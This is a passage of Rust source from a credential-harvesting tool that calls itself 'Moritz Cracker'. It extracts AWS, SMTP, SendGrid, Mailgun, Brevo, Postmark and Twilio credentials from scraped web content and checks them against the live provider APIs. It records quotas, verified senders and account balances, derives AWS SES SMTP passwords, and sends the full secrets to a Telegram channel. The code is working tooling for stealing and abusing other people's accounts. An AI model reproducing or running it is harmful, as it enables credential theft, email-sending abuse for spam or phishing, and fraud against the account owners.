        .send()
        .await
    {
        if r.status().as_u16() == 200 {
            res.valid = true;
            if let Ok(v) = r.json::<serde_json::Value>().await {
                res.server_name = v["Name"].as_str().unwrap_or("").into();
            }
        }
    }

    res
}

struct TwilioResult {
    valid: bool,
    name: String,
    balance: String,
}

async fn validate_twilio(client: &Client, sid: &str, token: &str) -> TwilioResult {
    let mut res = TwilioResult {
        valid: false,
        name: String::new(),
        balance: String::new(),
    };

    let url = format!("https://api.twilio.com/2010-04-01/Accounts/{}.json", sid);
    if let Ok(r) = client.get(&url).basic_auth(sid, Some(token)).send().await {
        if r.status().as_u16() == 200 {
            res.valid = true;
            if let Ok(v) = r.json::<serde_json::Value>().await {
                res.name = v["friendly_name"].as_str().unwrap_or("").into();
            }
        } else {
            return res;
        }
    } else {
        return res;
    }

    let bal_url = format!("https://api.twilio.com/2010-04-01/Accounts/{}/Balance.json", sid);
    if let Ok(r) = client.get(&bal_url).basic_auth(sid, Some(token)).send().await {
        if let Ok(v) = r.json::<serde_json::Value>().await {
            let b = v["balance"].as_str().unwrap_or("0");
            let c = v["currency"].as_str().unwrap_or("");
            res.balance = format!("{} {}", b, c);
        }
    }

    res
}

// ─────────────────────────────────────────────────────────────
//  TELEGRAM FORMATTERS
// ─────────────────────────────────────────────────────────────

fn fmt_aws(hit_id: i64, ak: &str, sk: &str, r: &AwsResult, source: &str) -> String {
    let mut b = String::new();
    b.push_str("🚨 <b>Moritz Cracker</b> 🚨\n\n");
    if r.ses_enabled {
        b.push_str(&format!("🟢 <b>HIT ID: #{}</b>\n", hit_id));
        b.push_str("🟢 <b>VALID AWS SES CREDENTIALS</b> 🟢\n\n");
        b.push_str(&format!("🔑 <b>Access Key:</b>\n<code>{}</code>\n\n", ak));
        b.push_str(&format!("🔒 <b>Secret Key:</b>\n<code>{}</code>\n\n", sk));
        b.push_str(&format!("🏢 <b>Account ID:</b> {}\n", r.account_id));
        b.push_str(&format!("👤 <b>User ID:</b> {}\n", r.user_id));
        b.push_str(&format!("📛 <b>ARN:</b> {}\n\n", r.user_arn));
        b.push_str("📊 <b>QUOTAS TOTAUX:</b>\n");
        b.push_str(&format!("📧 <b>Total Quota:</b> {} emails/day\n", fmt_int(r.ses_total_quota)));
        b.push_str(&format!("🌍 <b>Régions actives:</b> {}\n", r.ses_regions.len()));
        b.push_str(&format!("📬 <b>Senders vérifiés:</b> {}\n\n", r.ses_verified_count));

        let smtp_only = r.ses_regions.iter().all(|reg| reg.quota == 0)
            && r.ses_regions.iter().any(|reg| {
                reg.senders.iter().any(|s| s.contains("SMTP-only"))
            });

        if smtp_only {
            b.push_str("⚙️ <b>Access Mode:</b> SMTP-only (API access denied)\n\n");
            b.push_str("📮 <b>SES SMTP Ready:</b>\n");
            for reg in &r.ses_regions {
                b.push_str(&format!("   🖥️ <code>email-smtp.{}.amazonaws.com:587</code>\n", reg.region));
                b.push_str(&format!("   👤 User: <code>{}</code>\n", ak));
                let pw = derive_ses_smtp_password(sk, &reg.region);
                b.push_str(&format!("   🔑 Pass: <code>{}</code>\n", pw));
            }
            b.push_str("\n✅ <b>Status:</b> ✅ USABLE via SMTP\n");
        } else {
            b.push_str("🌍 <b>DÉTAIL PAR RÉGION:</b>");
            for reg in &r.ses_regions {
                b.push_str(&format!("\n\n🔘 <b>{}</b>\n", reg.region));
                b.push_str(&format!("   📊 Quota: {} emails/day\n", fmt_int(reg.quota)));
                b.push_str(&format!("   📬 Senders: {}", reg.senders.len()));
                for (i, s) in reg.senders.iter().enumerate() {
                    if i >= 5 {
                        b.push_str(&format!("\n      ... +{} more", reg.senders.len() - 5));
                        break;
                    }
                    b.push_str(&format!("\n      📧 <code>{}</code>", s));
                }
            }
            b.push_str("\n\n✅ <b>Status:</b> ✅ Full Access\n");
        }
    } else {
        b.push_str(&format!("🟠 <b>HIT ID: #{}</b>\n", hit_id));
        b.push_str("🟠 <b>VALID AWS — SES NOT USABLE</b> 🟠\n\n");
        b.push_str(&format!("🔑 <b>Access Key:</b>\n<code>{}</code>\n\n", ak));
        b.push_str(&format!("🔒 <b>Secret Key:</b>\n<code>{}</code>\n\n", sk));
        b.push_str(&format!("🏢 <b>Account ID:</b> {}\n", r.account_id));
        if !r.user_arn.is_empty() {
            b.push_str(&format!("📛 <b>ARN:</b> {}\n", r.user_arn));
        }
        b.push_str("\n⚠️ <b>Meaning:</b> creds authenticate to AWS but:\n");
        b.push_str("   • SES API returned nothing on 17 regions\n");
        b.push_str("   • SES SMTP auth also failed\n");
        b.push_str("   → SES not activated OR account paused\n");
        b.push_str("   → Other AWS services may still work\n");
    }

    if !source.is_empty() {
        b.push_str(&format!("\n🔗 <b>Source:</b> <code>{}</code>\n", source));
    }
    b.push_str(&format!("📅 <b>Found:</b> {}", now_str()));
    b
}

fn fmt_aws_partial(hit_id: i64, ak: &str, source: &str) -> String {
    let mut b = String::new();
    b.push_str("🚨 <b>Moritz Cracker</b> 🚨\n\n");
    b.push_str(&format!("🟠 <b>HIT ID: #{}</b>\n", hit_id));
    b.push_str("🟠 <b>AWS ACCESS KEY (NO SECRET)</b> 🟠\n\n");
    b.push_str(&format!("🔑 <b>Access Key:</b>\n<code>{}</code>\n\n", ak));
    if !source.is_empty() {
        b.push_str(&format!("🔗 <b>Source:</b> <code>{}</code>\n", source));
    }
    b.push_str(&format!("📅 <b>Found:</b> {}", now_str()));
    b
}

fn fmt_smtp(hit_id: i64, host: &str, port: &str, user: &str, pass: &str, source: &str) -> String {
    let mut b = String::new();
    b.push_str("🚨 <b>Moritz Cracker</b> 🚨\n\n");
    b.push_str(&format!("🟢 <b>HIT ID: #{}</b>\n", hit_id));
    b.push_str("🟢 <b>VALID SMTP</b> 🟢\n\n");
    b.push_str(&format!("🖥️ <b>Host:</b> <code>{}</code>\n", host));
    b.push_str(&format!("🔌 <b>Port:</b> <code>{}</code>\n", port));
    b.push_str(&format!("👤 <b>User:</b> <code>{}</code>\n", user));
    b.push_str(&format!("🔑 <b>Pass:</b> <code>{}</code>\n", pass));
    if !source.is_empty() {
        b.push_str(&format!("\n🔗 <b>Source:</b> <code>{}</code>\n", source));
    }
    b.push_str(&format!("📅 <b>Found:</b> {}", now_str()));
    b
}

fn fmt_sendgrid(hit_id: i64, key: &str, r: &SendGridResult, source: &str) -> String {
    let mut b = String::new();
    b.push_str("🚨 <b>Moritz Cracker</b> 🚨\n\n");
    b.push_str(&format!("🟢 <b>HIT ID: #{}</b>\n", hit_id));
    b.push_str("🟢 <b>VALID SENDGRID</b> 🟢\n\n");
    b.push_str(&format!("🔑 <b>API Key:</b>\n<code>{}</code>\n\n", key));
    if !r.account_type.is_empty() {
        b.push_str(&format!("💼 <b>Type:</b> {}\n", r.account_type));
    }
    if r.quota_total > 0 {
        b.push_str(&format!("📊 <b>Quota:</b> {}/{}\n", r.quota_remain, r.quota_total));
    }
    if !r.email_froms.is_empty() {
        b.push_str(&format!("\n📮 <b>Verified ({}):</b>", r.email_froms.len()));
        for (i, e) in r.email_froms.iter().enumerate() {
            if i >= 10 {
                break;
            }
            b.push_str(&format!("\n   📧 <code>{}</code>", e));
        }
    }
    if !source.is_empty() {
        b.push_str(&format!("\n🔗 <b>Source:</b> <code>{}</code>\n", source));
    }
    b.push_str(&format!("📅 <b>Found:</b> {}", now_str()));
    b
}

fn fmt_mailgun(hit_id: i64, key: &str, r: &MailgunResult, source: &str) -> String {
    let mut b = String::new();
    b.push_str("🚨 <b>Moritz Cracker</b> 🚨\n\n");
    b.push_str(&format!("🟢 <b>HIT ID: #{}</b>\n", hit_id));
    b.push_str("🟢 <b>VALID MAILGUN</b> 🟢\n\n");
    b.push_str(&format!("🔑 <b>API Key:</b>\n<code>{}</code>\n", key));
    if !r.domains.is_empty() {
        b.push_str(&format!("\n🌐 <b>Domains ({}):</b>\n", r.domains.len()));
        for d in &r.domains {
            b.push_str(&format!("   📧 <code>{}</code>\n", d));
        }
    }
    if !source.is_empty() {
        b.push_str(&format!("\n🔗 <b>Source:</b> <code>{}</code>\n", source));
    }
    b.push_str(&format!("📅 <b>Found:</b> {}", now_str()));
    b
}

fn fmt_brevo(hit_id: i64, key: &str, r: &BrevoResult, source: &str) -> String {
    let mut b = String::new();
    b.push_str("🚨 <b>Moritz Cracker</b> 🚨\n\n");
    b.push_str(&format!("🟢 <b>HIT ID: #{}</b>\n", hit_id));
    b.push_str("🟢 <b>VALID BREVO</b> 🟢\n\n");
    b.push_str(&format!("🔑 <b>API Key:</b>\n<code>{}</code>\n", key));
    if !r.email.is_empty() {
        b.push_str(&format!("📧 <b>Email:</b> {}\n", r.email));
    }
    if !r.company.is_empty() {
        b.push_str(&format!("🏢 <b>Company:</b> {}\n", r.company));
    }
    if r.quota > 0 {
        b.push_str(&format!("📊 <b>Quota:</b> {}/day\n", fmt_int(r.quota)));
    }
    if !source.is_empty() {
        b.push_str(&format!("\n🔗 <b>Source:</b> <code>{}</code>\n", source));
    }
    b.push_str(&format!("📅 <b>Found:</b> {}", now_str()));
    b
}

fn fmt_postmark(hit_id: i64, token: &str, r: &PostmarkResult, source: &str) -> String {
    let mut b = String::new();
    b.push_str("🚨 <b>Moritz Cracker</b> 🚨\n\n");
    b.push_str(&format!("🟢 <b>HIT ID: #{}</b>\n", hit_id));
    b.push_str("🟢 <b>VALID POSTMARK</b> 🟢\n\n");
    b.push_str(&format!("🔑 <b>Token:</b>\n<code>{}</code>\n", token));
    if !r.server_name.is_empty() {
        b.push_str(&format!("🖥️ <b>Server:</b> {}\n", r.server_name));
    }
    if !source.is_empty() {
        b.push_str(&format!("\n🔗 <b>Source:</b> <code>{}</code>\n", source));
    }
    b.push_str(&format!("📅 <b>Found:</b> {}", now_str()));
    b
}

fn fmt_twilio(hit_id: i64, sid: &str, token: &str, r: &TwilioResult, source: &str) -> String {
    let mut b = String::new();
    b.push_str("🚨 <b>Moritz Cracker</b> 🚨\n\n");
    b.push_str(&format!("🟢 <b>HIT ID: #{}</b>\n", hit_id));
    b.push_str("🟢 <b>VALID TWILIO</b> 🟢\n\n");
    b.push_str(&format!("🆔 <b>SID:</b> <code>{}</code>\n", sid));
    b.push_str(&format!("🔑 <b>Token:</b> <code>{}</code>\n", token));
    if !r.name.is_empty() {
        b.push_str(&format!("📛 <b>Name:</b> {}\n", r.name));
    }
    if !r.balance.is_empty() {
        b.push_str(&format!("💰 <b>Balance:</b> {}\n", r.balance));
    }
    if !source.is_empty() {
        b.push_str(&format!("\n🔗 <b>Source:</b> <code>{}</code>\n", source));
    }
    b.push_str(&format!("📅 <b>Found:</b> {}", now_str()));
    b
}

// ─────────────────────────────────────────────────────────────
//  MAIN PROCESSOR
// ─────────────────────────────────────────────────────────────

pub async fn process_body(state: &Arc<CheckerState>, body: &str, source_url: &str) -> Vec<String> {
    let creds = extract_credentials(body, source_url);
    let mut services_found = Vec::new();
    let from_mails = extract_from_mails(body);

    for cred in creds {
        let mut vals: Vec<String> = cred.fields.values().cloned().collect();
        vals.sort();
        let key = format!("{}:{}", cred.service, vals.join("|"));
        if state.already_seen(&key).await {
            continue;
        }

        state.checked_count.fetch_add(1, Ordering::Relaxed);
        let hit_id = state.next_hit_id();
        let mut msg = String::new();

        match cred.service.as_str() {
            "aws" => {
                let ak = cred.fields.get("AWS_ACCESS_KEY_ID").cloned().unwrap_or_default();
                let sk = cred.fields.get("AWS_SECRET_ACCESS_KEY").cloned().unwrap_or_default();
                let r = validate_aws(&state.client, &ak, &sk).await;
                if r.valid {
                    msg = fmt_aws(hit_id, &ak, &sk, &r, &cred.source);
                    services_found.push("aws".into());
                }
            }
            "aws_partial" => {
                let ak = cred.fields.get("AWS_ACCESS_KEY_ID").cloned().unwrap_or_default();
                msg = fmt_aws_partial(hit_id, &ak, &cred.source);
                services_found.push("aws_partial".into());
            }
            "smtp" => {
                let host = cred.fields.get("SMTP_HOST").cloned().unwrap_or_default();
                let port = cred.fields.get("SMTP_PORT").cloned().unwrap_or_else(|| "587".into());
                let user = cred.fields.get("SMTP_USER").cloned().unwrap_or_default();
                let pass = cred.fields.get("SMTP_PASS").cloned().unwrap_or_default();
                let r = validate_smtp(&host, &port, &user, &pass).await;
                if r.valid {
                    msg = fmt_smtp(hit_id, &host, &port, &user, &pass, &cred.source);
                    services_found.push("smtp".into());
                }
            }
            "sendgrid" => {
                let key = cred.fields.get("SENDGRID_API_KEY").cloned().unwrap_or_default();
                let r = validate_sendgrid(&state.client, &key).await;
                if r.valid {
                    msg = fmt_sendgrid(hit_id, &key, &r, &cred.source);
                    services_found.push("sendgrid".into());
                }
            }
            "mailgun" => {
                let key = cred.fields.get("MAILGUN_API_KEY").cloned().unwrap_or_default();
                let r = validate_mailgun(&state.client, &key).await;
                if r.valid {
                    msg = fmt_mailgun(hit_id, &key, &r, &cred.source);
                    services_found.push("mailgun".into());
                }
            }
            "brevo" => {
                let key = cred.fields.get("BREVO_API_KEY").cloned().unwrap_or_default();
                let r = validate_brevo(&state.client, &key).await;
                if r.valid {
                    msg = fmt_brevo(hit_id, &key, &r, &cred.source);
                    services_found.push("brevo".into());
                }
            }
            "postmark" => {
                let token = cred.fields.get("POSTMARK_TOKEN").cloned().unwrap_or_default();
                let r = validate_postmark(&state.client, &token).await;
                if r.valid {
                    msg = fmt_postmark(hit_id, &token, &r, &cred.source);
                    services_found.push("postmark".into());
                }
            }
            "twilio" => {
                let sid = cred.fields.get("TWILIO_SID").cloned().unwrap_or_default();
                let token = cred.fields.get("TWILIO_AUTH_TOKEN").cloned().unwrap_or_default();
                let r = validate_twilio(&state.client, &sid, &token).await;
                if r.valid {
                    msg = fmt_twilio(hit_id, &sid, &token, &r, &cred.source);
                    services_found.push("twilio".into());
                }
            }
            _ => {}
        }

        if !msg.is_empty() {
            if !from_mails.is_empty() {
                msg.push_str("\n\n📨 <b>From Mails:</b>");
                for mail in &from_mails {
                    msg.push_str(&format!("\n   📧 <code>{}</code>", mail));
                }
            }
            state.valid_count.fetch_add(1, Ordering::Relaxed);
            state.send_telegram(&msg).await;
        }
    }

    services_found
}

fn extract_from_mails(body: &str) -> Vec<String> {
    let mut mails: Vec<String> = Vec::new();
    let mut seen: HashSet<String> = HashSet::new();

    let from_re = Regex::new(
        r#"(?i)(?:mail[_.]?from|from[_.]?(?:email|address|mail|addr)|sender[_.]?(?:email|address|mail)?|reply[_.]?to|return[_.]?path|envelope[_.]?from|MAIL_FROM_ADDRESS|MAIL_FROM_NAME|DEFAULT_FROM_EMAIL|FROM_EMAIL|SENDER_EMAIL)\s*[:=]\s*["']?([a-zA-Z0-9._%+\-]+@[a-zA-Z0-9.\-]+\.[a-zA-Z]{2,})["']?"#,
    )
    .unwrap();
    for cap in from_re.captures_iter(body) {
        let email = cap.get(1).unwrap().as_str().to_lowercase();
        if is_valid_from_mail(&email) && seen.insert(email.clone()) {
            mails.push(email);
        }
    }

    let inline_re = Regex::new(
        r#"(?i)(?:from|sender|mailfrom)\s*[:=>\]}\)]\s*["']?([a-zA-Z0-9._%+\-]+@[a-zA-Z0-9.\-]+\.[a-zA-Z]{2,})["']?"#,
    )
    .unwrap();
    for cap in inline_re.captures_iter(body) {
        let email = cap.get(1).unwrap().as_str().to_lowercase();
        if is_valid_from_mail(&email) && seen.insert(email.clone()) {
            mails.push(email);
        }
    }

    mails
}

fn is_valid_from_mail(email: &str) -> bool {
    if email.len() < 5 || email.len() > 200 {
        return false;
    }
    if !email.contains('@') || !email.contains('.') {
        return false;
    }
    let bad = [
        "example.com",
        "test.com",
        "localhost",
        "your-email",
        "changeme",
        "placeholder",
        "noreply@example",
        "user@domain",
    ];
    if bad.iter().any(|b| email.contains(b)) {
        return false;
    }
    true
}
